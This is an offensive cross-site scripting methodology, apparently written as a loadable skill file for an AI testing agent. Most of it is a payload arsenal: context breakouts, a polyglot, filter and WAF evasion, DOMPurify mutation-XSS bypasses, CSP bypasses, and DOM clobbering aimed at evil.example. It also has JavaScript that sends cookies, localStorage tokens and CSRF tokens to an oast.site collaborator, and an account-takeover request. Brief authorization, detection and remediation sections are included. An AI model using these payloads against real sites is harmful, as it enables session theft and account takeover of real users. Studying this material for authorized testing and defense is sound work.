---
name: godmode-xss
description: "Cross-site scripting for authorized web testing: detect and exploit reflected, stored, DOM-based, and mutation (mXSS) XSS across classic and SPA stacks. Covers context-aware payload crafting (HTML, attribute, JS, URL, CSS), DOM source→sink tracing, framework-specific sinks and bypasses (Angular sandbox/CSTI, React dangerouslySetInnerHTML, Vue v-html), sanitizer bypass (DOMPurify mXSS), CSP bypass (JSONP, strict-dynamic, DOM clobbering), dangling markup, WAF/filter evasion, and real post-exploitation beyond alert(1): cookie/token theft, session riding, and full account takeover. Load when testing any parameter, header, path, DOM sink, postMessage, or stored field that renders into a page, or when triaging suspected XSS or a sanitizer/CSP bypass."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / Single-page app"
severity: high
difficulty: intermediate
triggers:
  - "xss"
  - "cross-site scripting"
  - "reflected xss"
  - "stored xss"
  - "dom xss"
  - "mutation xss"
  - "mxss"
  - "csp bypass"
  - "dompurify bypass"
  - "html injection"
  - "account takeover via xss"
tags:
  - injection
  - web
  - client-side
  - owasp-top-10
mitre:
  - T1059.007
  - T1189
cwe:
  - CWE-79
  - CWE-80
  - CWE-116
owasp:
  - "A03:2021"
  - "WSTG-CLNT-01"
  - "WSTG-INPV-01"
capec:
  - CAPEC-63
  - CAPEC-588
tools:
  - burp-suite
  - dom-invader
  - xsstrike
  - dalfox
  - interactsh
  - eval-villain
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-ssrf
  - godmode-rce
  - godmode-sqli
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Cross-site scripting"
    url: "https://portswigger.net/web-security/cross-site-scripting"
    kind: docs
  - title: "PortSwigger — XSS cheat sheet"
    url: "https://portswigger.net/web-security/cross-site-scripting/cheat-sheet"
    kind: docs
  - title: "PortSwigger Research — Bypassing CSP via DOM clobbering"
    url: "https://portswigger.net/research/bypassing-csp-via-dom-clobbering"
    kind: research
  - title: "PortSwigger Research — DOM clobbering strikes back"
    url: "https://portswigger.net/research/dom-clobbering-strikes-back"
    kind: research
  - title: "OWASP WSTG — Testing for Cross Site Scripting"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting"
    kind: standard
  - title: "OWASP DOM Clobbering Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — XSS Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection"
    kind: research
  - title: "DOMPurify advisory — nesting-based mXSS (CVE-2024-47875, GHSA-mmhx-hmwv-wh4m)"
    url: "https://github.com/cure53/DOMPurify/security/advisories/GHSA-mmhx-hmwv-wh4m"
    date: "2024-10"
    kind: advisory
  - title: "NVD — CVE-2025-26791 (DOMPurify SAFE_FOR_TEMPLATES bypass)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-26791"
    date: "2025-02"
    kind: cve
  - title: "DEF CON 33 — DOMino Effect: automated DOM clobbering gadget discovery"
    url: "https://www.cs.jhu.edu/~susuyu/assets/domino/DEFCON%2033_%20DOMino%20Effect.pdf"
    date: "2025-08"
    kind: talk
  - title: "PortSwigger Research — HyperText Mischief Language (15-sanitizer mXSS survey, Gareth Heyes)"
    url: "https://portswigger.net/research/hypertext-mischief-language"
    date: "2025-12"
    kind: research
  - title: "PortSwigger Research — Scalable Vector Grief (SVG-based XSS)"
    url: "https://portswigger.net/research/scalable-vector-grief"
    kind: research
  - title: "PortSwigger Research — Bypassing Firefox's HTML Sanitizer API"
    url: "https://portswigger.net/research/bypassing-firefoxs-html-sanitizer-api"
    kind: research
  - title: "PortSwigger Research — Achieving the impossible: XSS in innerHTML without equals"
    url: "https://portswigger.net/research/achieving-the-impossible-xss-in-innerhtml-without-equals"
    kind: research
  - title: "PortSwigger Research — Abusing JavaScript frameworks to bypass XSS mitigations"
    url: "https://portswigger.net/research/abusing-javascript-frameworks-to-bypass-xss-mitigations"
    kind: research
  - title: "PortSwigger Research — Blind trust: stealing credentials through CSP"
    url: "https://portswigger.net/research/blind-trust-stealing-credentials-through-csp"
    date: "2026-11"
    kind: research
  - title: "PortSwigger Daily Swig — DOMPurify mXSS via MathML namespace confusion"
    url: "https://portswigger.net/daily-swig/dompurify-mutation-xss-bypass-achieved-through-mathml-namespace-confusion"
    kind: research
  - title: "Sonar — mXSS: the vulnerability hiding in your code"
    url: "https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/"
    kind: research
  - title: "HackTricks — XSS (Cross Site Scripting)"
    url: "https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting"
    kind: research
---

# Cross-Site Scripting — Offensive Testing Methodology

XSS is the execution of attacker-controlled JavaScript in a victim's authenticated browser session. The bar for a real finding is no longer `alert(1)` — modern programs want proven impact: session/token theft, CSRF-token exfiltration, API calls as the victim, and full account takeover. The hard part today is *context* (where your input lands), *sanitizers* (DOMPurify et al.), and *CSP* (what even runs if you inject). Win those three and the payload is trivial.

> **Authorization:** Only test inputs within a written, authorized scope. Stealing real users' cookies/tokens or firing actions as other users can affect live accounts — use a canary account you control or your own second session, and gate anything that touches other users' data. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map every sink.** Reflected (params, path, headers), stored (comments, profile, filenames, logs viewed in-app), and DOM (client-side JS writing user input to a sink).
2. **Identify the context** of each reflection: HTML text, tag attribute (quoted/unquoted), inside `<script>`, URL attribute, CSS, or an event handler. Context dictates the escape.
3. **Break out** of the context with the minimum characters, then confirm JS execution.
4. **Beat the defenses in order:** sanitizer → CSP → WAF. Each needs a different technique.
5. **Prove impact safely:** exfiltrate your *own* canary cookie/token, or demonstrate an authenticated action, to a collaborator you control.
6. **Report** with the exact context, payload, and remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

Proxy the app through Burp. Catalog where input appears and *how* it is encoded there.

```text
# Reflected vectors
?q=FUZZ  &name=FUZZ  /search/FUZZ  (path)
Headers: Referer, User-Agent, X-Forwarded-For, Origin  (often logged and rendered in admin panels → stored)
# Stored vectors
profile bio, display name, comments, support tickets, filenames, CSV/export fields, SVG uploads
# DOM vectors — grep client JS for sources → sinks
sources: location.*, document.URL, document.referrer, window.name, postMessage, localStorage, document.cookie
sinks:   innerHTML, outerHTML, insertAdjacentHTML, document.write, eval, setTimeout(str),
         Function(), .src/.href=, jQuery .html()/.append(), element.setAttribute('on*', ...)
```

Use **DOM Invader** (built into Burp's browser) to auto-trace source→sink and to find DOM clobbering and `postMessage` gadgets. Use **Eval Villain** (browser extension) to hook sinks and reveal where your input reaches `eval`/`innerHTML` at runtime.

---

## Detection & Triage

Fire a **unique, harmless canary** first, then grep the response for how it was transformed. This tells you the context *and* the encoding before you craft a breakout.

```text
# Canary that survives most encoders and is greppable
gm0x"'<>`{{7*7}}
```

Decision tree from what you see reflected:

- `gm0x"'<>` **verbatim in HTML text** → inject a tag: `<img src=x onerror=...>` or `<svg onload=...>`.
- Inside a **quoted attribute** (`value="gm0x..."`) → break out: `"><svg onload=...>` or, if tag-breakout is filtered, add an event handler: `" autofocus onfocus=... x="`.
- Inside **`<script>`** as a string → break the string/statement: `';alert(document.domain)//` or `</script><svg onload=...>`.
- In a **URL sink** (`href`/`src`) → `javascript:` URI: `javascript:alert(document.domain)`.
- Angle brackets survive but get **HTML-encoded on output** (`&lt;`) → likely not HTML-context XSS; pivot to attribute/JS/DOM context or a sanitizer bypass.
- `{{7*7}}` renders as `49` → you may have **client-side template injection (CSTI)**, not plain XSS — see Angular/Vue below.
- Nothing reflects in HTTP but input flows through JS → **DOM XSS**; trace the sink.

Confirm execution without noisy `alert()` spam where OPSEC matters:

```js
// quiet confirmation — beacon to your collaborator instead of a popup
new Image().src='//<id>.oast.site/x?c='+encodeURIComponent(document.domain)
```

---

## Exploitation

### Reflected & stored — context-specific breakouts

```html
<!-- HTML text context -->
<svg onload=alert(document.domain)>
<img src=x onerror=alert(document.domain)>
<!-- quoted attribute, tag-breakout blocked: inject an event handler -->
" autofocus onfocus=alert(document.domain) tabindex=1 x="
<!-- script string context -->
'-alert(document.domain)-'
</script><svg onload=alert(document.domain)>
<!-- href/src URL context -->
javascript:alert(document.domain)
<!-- when only a few tags/attrs pass a filter, iframe srcdoc double-encodes -->
<iframe srcdoc="&lt;svg onload=alert(document.domain)&gt;"></iframe>
```

Stored XSS is higher impact (fires for every viewer, often an admin). Prioritize fields rendered in **privileged** views (admin dashboards, log/audit viewers, moderation queues) — a payload in a `User-Agent` or support ticket that an admin opens can yield an admin session.

### DOM-based XSS

Find the source→sink in JS, then craft input that reaches the sink unescaped.

```js
// Example sink
document.getElementById('out').innerHTML = location.hash.slice(1);
// Exploit URL (hash is not sent to the server → invisible in server logs)
https://target/#<img src=x onerror=alert(document.domain)>
```

`location.hash`, `window.name`, and `postMessage` are the stealthiest sources (client-only). For `postMessage` sinks, check the handler's `origin` validation — a missing/loose check means any page you control can `frame + postMessage` the payload.

### Mutation XSS (mXSS) & sanitizer bypass

mXSS abuses the fact that the browser's HTML parser *re-serializes and mutates* markup after a sanitizer has approved it. A string that is inert when the sanitizer sees it becomes a live script after the DOM "fixes up" nesting. This is the main way to beat DOMPurify.

```html
<!-- Classic mXSS shape: foreign-content / nesting confusion the parser rewrites.
     Exact working payloads are version-specific; test against the target's build. -->
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
<!-- SVG/MathML namespace confusion flips parsing rules on reserialization -->
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
```

If the target bundles DOMPurify, fingerprint its version (`DOMPurify.version` in console, or source maps) and match it to a known bypass below. Report the exact version — the fix is "upgrade."

### Framework-specific sinks

```text
# Angular — CSTI / sandbox. If {{7*7}} => 49, you have expression injection.
{{constructor.constructor('alert(document.domain)')()}}
{{$on.constructor('alert(1)')()}}        # older Angular
# Modern Angular escapes interpolation; the real risk is bypassSecurityTrust* / [innerHTML]
# with a trustedResourceUrl sink, or ng-template injection.

# React — JSX auto-escapes text. The sink is dangerouslySetInnerHTML={{__html: userInput}}
# and href={userInput} ("javascript:" URIs). Also unvalidated <a href> / img src props.

# Vue — mustache {{ }} escapes; the sink is v-html="userInput".
{{_c.constructor('alert(1)')()}}         # Vue 2 template/expression contexts
# Vue 3 removed many gadgets; focus on v-html and dynamic :href.

# Handlebars/other logic-less templates => see godmode-ssti for SERVER-side rendering.
```

Rule of thumb: in a modern SPA, text interpolation is safe; the bug is almost always a **raw-HTML sink** (`v-html`, `dangerouslySetInnerHTML`, `[innerHTML]`, `bypassSecurityTrust*`) or a **URL binding** accepting `javascript:`.

### DOM clobbering (when script injection is blocked but HTML injection isn't)

When you can inject HTML but not `<script>`/event handlers (markdown renderers, strict sanitizers that allow `id`/`name`), you can *clobber* a global variable or property the app's own JS reads, redirecting it to a value you control. This is the bridge to CSP bypass (below).

```html
<!-- clobber window.CONFIG.url that the app later uses in a script src / fetch -->
<a id="CONFIG"><a id="CONFIG" name="url" href="https://evil.example/x.js">
<!-- two-element form to clobber a nested property (DOM collections) -->
<form id="x"><input name="attributes"></form>
```

---

## Payload Arsenal

High-signal, context-first selection below. The **exhaustive copy-paste set** — every context breakout, tagless/attributeless/parens-less variant, polyglots, CSP-bypass gadgets, framework sinks (Angular/React/Vue/Svelte/Next/htmx), SVG/MathML mXSS shapes, sanitizer-specific bypasses, and exfil/ATO payloads — is in [`arsenal.md`](arsenal.md). Fingerprint the context, sanitizer, and CSP first; pick the matching block, don't spray.

```html
<!-- POLYGLOT: one string that fires in HTML-text, attribute, script-string, and comment contexts -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
<!-- HTML text -->
<svg onload=alert(document.domain)>            <img src=x onerror=alert(document.domain)>
<details open ontoggle=alert(1)>               <video><source onerror=alert(1)>
<!-- quoted attribute, tag-breakout filtered → inject a handler -->
" autofocus onfocus=alert(document.domain) tabindex=1 x="
<!-- no parentheses / no spaces -->
<svg onload=alert`1`>        <svg/onload=alert(1)>        <img/src/onerror=alert(1)>
<!-- no "alert"/"eval" literal: build the name -->
<svg onload="window['al'+'ert'](document.domain)">
<img src=x onerror="top[/al/.source+/ert/.source]`1`">
<!-- script-string context breakouts -->
'-alert(document.domain)-'        \'-alert(1)//        </script><svg onload=alert(1)>
<!-- URL/href context -->
javascript:alert(document.domain)                 data:text/html,<script>alert(1)</script>
<!-- entity-decoded inside attributes -->
<a href="javascript&colon;alert(1)">x</a>         <a href="&#106;avascript:alert(1)">x</a>
<!-- mXSS: foreign-content / namespace confusion the parser rewrites after sanitizer approval -->
<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>
<svg><style>&lt;img src onerror=alert(1)&gt;
<!-- CSP bypass via JSONP on an allowlisted host -->
<script src="https://allowed.cdn/jsonp?callback=alert(document.domain)//"></script>
<!-- CSP: missing base-uri → hijack relative script loads -->
<base href="//evil.example/">
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; refresh on every `last_verified` bump. Verify fix versions against the vendor release notes before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-10 | **CVE-2024-47875 — nesting-based mXSS bypass** | DOMPurify < 2.5.0 / < 3.1.3 | Deeply nested markup defeats depth checks; fix adds stricter nesting handling — Cure53 advisory |
| 2024-09 | **CVE-2024-45801 — related nesting bypass** | DOMPurify (pre-fix branches) | Second nesting route; backporters must take both — GHSA / GitLab advisory |
| 2025-02 | **CVE-2025-26791 — SAFE_FOR_TEMPLATES regex bypass** | DOMPurify < 3.2.4 with `SAFE_FOR_TEMPLATES` | Template-literal handling lets `${}` survive sanitization — NVD |
| 2025-08 | **DOMino Effect — automated clobbering gadget discovery** | Sites reusing popular client libs (e.g. Google API client gadgets) | Tooling to auto-find clobbering→XSS gadgets; cites DOM-clobbering XSS CVEs — DEF CON 33 |
| 2025-12 | **HyperText Mischief Language — 15-sanitizer mXSS survey** (Gareth Heyes) | symfony/html-sanitizer, AntiSamy, Loofah, OWASP java-html-sanitizer, HtmlSanitizer (.NET), and more across JS/PHP/Java/.NET/Python/Rust/Ruby | New mXSS via a modern HTML feature that streams a `<template>`'s content into a location marked by a processing instruction; a raw-text `<style>` reparses when moved into MathML/SVG. Verify each lib's current patch — PortSwigger Research |
| 2024–2025 | **DOMPurify mXSS via MathML/SVG namespace confusion** | DOMPurify + browsers that mutate foreign content on reserialization | Serialization of foreign content yields a live `<img onerror>` after approval; tied to CVE-2024-47875 / -45801 class — PortSwigger Daily Swig / Cure53 |
| ongoing | **Scalable Vector Grief — SVG as a persistent XSS carrier** | Apps that store/serve user SVG inline or same-origin | `<svg>` with `<script>`/`<foreignObject>`/animated `href`; inline SVG runs script in the host origin — PortSwigger Research |
| 2026-11 | **Blind trust — stealing credentials through CSP** | Apps whose CSP `report-uri`/form handling leaks via policy | CSP itself abused to exfiltrate credentials/secrets; relevant when scripting is blocked — PortSwigger Research |
| ongoing | **Firefox Sanitizer API (`setHTML`) bypasses** | Sites adopting the native `Element.setHTML()`/Sanitizer API as a DOMPurify replacement | Native sanitizer is not automatically safe; parser quirks still mutate — PortSwigger Research |
| ongoing | **XSS in innerHTML without `=`** | Filters that block `=` in handlers | Handler assignment achievable without an equals sign via parser tricks — PortSwigger Research |
| ongoing | **CSP bypass via DOM clobbering** | `script-src` relying on a var the page reads for nonces/base | Clobber the config the loader trusts — PortSwigger research |
| ongoing | **Framework-gadget CSP bypass** (Angular/Vue/etc. on allowlist) | `unsafe-eval` or an allowlisted framework host | Trusted framework interprets injected markup as code — PortSwigger "Abusing JS frameworks" |

If you cannot confirm an exact CVE/fix version, cite the technique and the vendor advisory rather than guessing a number. The DOMPurify CVEs (`2024-47875`, `2024-45801`, `2025-26791`) are all "upgrade to the latest build" fixes — report the exact `DOMPurify.version`.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — exhaustive WAF/filter evasion, the complete CSP-bypass decision matrix (JSONP, `strict-dynamic`, `unsafe-eval`, missing `base-uri`/`object-src`, nonce reuse/predictability, DOM clobbering, Trusted Types gaps), sanitizer-version-specific bypasses, and dangling-markup exfil — is in [`bypasses.md`](bypasses.md). Cross-surface WAF evasion lives in `godmode-waf-bypass`. **Fingerprint first:** read the CSP header/`<meta>`, identify the sanitizer and its version (`DOMPurify.version`), and probe the WAF before crafting.

| Defense in place | Bypass class |
|---|---|
| WAF signature on `<script>`/`alert`/`on*=` | tagless/attributeless vectors, keyword-build, entity/encoding, case toggle, exotic tags (`<details ontoggle>`, `<marquee onstart>`) |
| HTML sanitizer (DOMPurify et al.) | mXSS via foreign-content/namespace confusion + browser reserialization; version-specific gadget |
| CSP `script-src` allowlist | JSONP on an allowlisted host; framework gadget; `strict-dynamic` trust propagation |
| CSP without `base-uri`/`object-src` | `<base href>` relative-script hijack; `<object data="javascript:">` |
| CSP nonce-based | DOM-clobber the config that supplies the nonce/loader; predictable/reused nonce |
| Scripting fully blocked | dangling-markup injection to exfil CSRF tokens/secrets; CSP-report exfil |

### Filter evasion (character/keyword blocks)

```html
<!-- no parentheses -->
<svg onload=alert`1`>
<!-- no 'alert'/eval keyword: build from strings -->
<svg onload="window['al'+'ert'](document.domain)">
<img src=x onerror="top[/al/.source+/ert/.source](1)">
<!-- case + unusual tags/attrs -->
<SvG/OnLoAd=alert(1)>  <details open ontoggle=alert(1)>  <marquee onstart=alert(1)>
<!-- encoding: HTML entities decode inside attributes -->
<a href="javascript&colon;alert(1)">x</a>
<a href="&#106;avascript:alert(1)">x</a>
<!-- whitespace/newline splits (handlers accept tab/newline/FF) -->
<img src=x onerror="&#9;alert(1)">
```

### CSP bypass (what runs even after injection)

Fingerprint the policy first (`Content-Security-Policy` header or `<meta>`), then pick the gap:

```text
# 1. Missing/weak directives
object-src not set + plugins allowed  -> <object data="javascript:...">
base-uri not set + nonce'd scripts    -> <base href=//evil> hijacks relative script loads
# 2. Allowlisted host hosts a JSONP endpoint => inject a <script src> to it with a callback
<script src="https://allowed.cdn/jsonp?callback=alert(document.domain)//"></script>
# 3. 'strict-dynamic' => if you can inject into an ALREADY-trusted script's input, it propagates trust
# 4. 'unsafe-eval' present => template/gadget-based execution (Angular CSTI, library sinks)
# 5. DOM clobbering the var that supplies the nonce/base/loader config (see above)
```

The reliable modern wins are: an in-scope **JSONP** or Angular/library host on the allowlist, a missing **`base-uri`/`object-src`**, or **DOM clobbering** a value the trusted loader consumes. Full set in `godmode-waf-bypass`.

### Dangling markup injection (when scripting is fully blocked by CSP)

Exfiltrate data (CSRF tokens, secrets in the DOM) without executing JS by injecting an unterminated attribute that swallows page markup up to the next quote into a request to your server:

```html
<!-- everything from here to the next ' is sent to evil.example as the img URL -->
<img src='//evil.example/log?x=
<!-- or via a dangling <a>/<form> when img-src CSP blocks it -->
<form action='//evil.example/log'><input name=x value='
```

---

## Proving Impact (Safe PoC)

Go beyond `alert(1)`. Use a **canary account you control** and send proof to *your* collaborator — never exfiltrate real users' data.

```js
// 1. Session/cookie theft (only non-HttpOnly cookies are reachable via JS)
new Image().src='//<id>.oast.site/c?'+encodeURIComponent(document.cookie);
// 2. Token theft from storage (common in SPAs: JWT in localStorage)
fetch('//<id>.oast.site/t?'+encodeURIComponent(localStorage.getItem('access_token')));
// 3. Exfiltrate anti-CSRF token from the DOM to enable a privileged action
fetch('//<id>.oast.site/csrf?'+document.querySelector('[name=csrf]').value);
// 4. Account takeover: use the victim's session to change email/add an OAuth app
fetch('/api/account/email',{method:'POST',credentials:'include',
  headers:{'content-type':'application/json'},
  body:JSON.stringify({email:'attacker+canary@yourdomain.test'})});
```

For the report, capture: the vulnerable request/response showing the reflection/sink, the exact payload, a screenshot of execution, and (for stored) which viewer role triggers it. Prefer demonstrating ATO on your own second account rather than hijacking a real one.

---

## Detection / Defender View

- **In logs:** request parameters/headers containing `<`, `on\w+=`, `javascript:`, `<svg`, `<img`, `srcdoc`, backticks; sudden outbound requests from clients to unknown domains (exfil beacons); `Referer`/`User-Agent` carrying HTML (stored-XSS seeding of admin views).
- **Signatures/queries:** WAF rules (OWASP CRS 941xxx) for XSS patterns; CSP **`report-uri`/`report-to`** violation reports are a high-signal detection — a spike in `script-src`/`base-uri`/`object-src` violations often means an injection attempt in progress.
- **Hunt:** admin/privileged accounts loading resources from external hosts; `document.cookie`/`localStorage` reads followed by fetch/Image to new domains (client telemetry/RASP); repeated distinct payload shapes against one field (fuzzing).
- **Client telemetry:** Trusted Types violation reports pinpoint the exact sink an attacker reached.

## Remediation

- **Context-aware output encoding** at every sink — HTML-entity-encode in HTML/attribute context, JS-string-encode in script context, URL-encode in URL context. Use the framework's auto-escaping and never bypass it.
- **Avoid raw-HTML sinks.** No `innerHTML`/`v-html`/`dangerouslySetInnerHTML`/`[innerHTML]`/`bypassSecurityTrust*` on user data. Where HTML must be rendered, sanitize with an up-to-date **DOMPurify** (pin a current version; the CVEs above are "upgrade" fixes) and keep it patched.
- **Adopt Trusted Types** (`Content-Security-Policy: require-trusted-types-for 'script'`) to make dangerous DOM sinks throw unless input passes a policy — this structurally kills most DOM XSS.
- **Strict CSP as defense-in-depth:** nonce-based `script-src` with `'strict-dynamic'`, plus explicit `object-src 'none'` and `base-uri 'none'`; do not allowlist hosts that serve JSONP/user content.
- **Cookies `HttpOnly` + `Secure` + `SameSite`**; keep tokens out of JS-readable storage where possible.
- **Validate `postMessage` origins** and `targetOrigin`; validate `javascript:`/`data:` out of URL bindings.

## Engagement Cheatsheet

```bash
# 1. canary to find context + encoding
gm0x"'<>`{{7*7}}   -> grep response for how it was transformed
# 2. break out per context
HTML:  <svg onload=alert(document.domain)>
attr:  " autofocus onfocus=alert(document.domain) x="
JS:    '-alert(document.domain)-'
URL:   javascript:alert(document.domain)
DOM:   #<img src=x onerror=alert(document.domain)>
# 3. beat defenses in order
sanitizer -> mXSS (nesting / SVG-MathML)   CSP -> JSONP/base-uri/clobbering   WAF -> encoding/no-parens
# 4. automate discovery
dalfox url 'https://target/?q=FUZZ'      python3 xsstrike.py -u 'https://target/?q=FUZZ'
# 5. prove impact to YOUR collaborator, then report with context + remediation
```

## Pitfalls & OPSEC

- `alert()` is blocked/annoying in some contexts — use `print()`, `confirm()`, or a quiet OAST beacon to confirm.
- HttpOnly cookies are invisible to JS; "cookie theft" fails silently — pivot to token/CSRF-token theft or in-session actions.
- Reflected ≠ exploitable: if angle brackets are HTML-encoded on output, you need a different context, not more payloads.
- Stored payloads can fire for **real users/admins** — scope carefully, use benign PoCs, and clean up test artifacts.
- DOM XSS via `location.hash`/`window.name` leaves little or no server-side evidence but still executes — note it in the report.
- Sanitizer bypasses are version-specific; a payload that works on one DOMPurify build fails on another — fingerprint first.
- Blind/stored XSS may fire hours later in an admin panel — tag each payload with a unique ID so you can attribute the callback.

## Key References

- CWE-79 (XSS), CWE-80, CWE-116 (improper encoding); OWASP A03:2021; WSTG-CLNT-01 / WSTG-INPV-01; CAPEC-63 / CAPEC-588; ATT&CK T1059.007, T1189.
- PortSwigger Web Security Academy — Cross-site scripting, and the XSS cheat sheet — https://portswigger.net/web-security/cross-site-scripting
- PortSwigger Research — Bypassing CSP via DOM clobbering; DOM clobbering strikes back — https://portswigger.net/research
- OWASP WSTG — Testing for XSS; OWASP DOM Clobbering Prevention Cheat Sheet — https://owasp.org
- PayloadsAllTheThings — XSS Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- DOMPurify advisories — CVE-2024-47875, CVE-2024-45801, CVE-2025-26791 — https://github.com/cure53/DOMPurify/security/advisories
- DEF CON 33 — DOMino Effect (DOM clobbering gadget discovery, 2025)
- PortSwigger Research — HyperText Mischief Language (2025 15-sanitizer mXSS survey), Scalable Vector Grief, Bypassing Firefox's HTML Sanitizer API, XSS in innerHTML without equals, Abusing JS frameworks, Blind trust: stealing credentials through CSP — https://portswigger.net/research
- Sonar — mXSS: the vulnerability hiding in your code — https://www.sonarsource.com/blog/mxss-the-vulnerability-hiding-in-your-code/
- Companion files in this skill folder: `arsenal.md` (full payloads), `bypasses.md` (full WAF/CSP/sanitizer bypasses)
- HackTricks — XSS — https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting
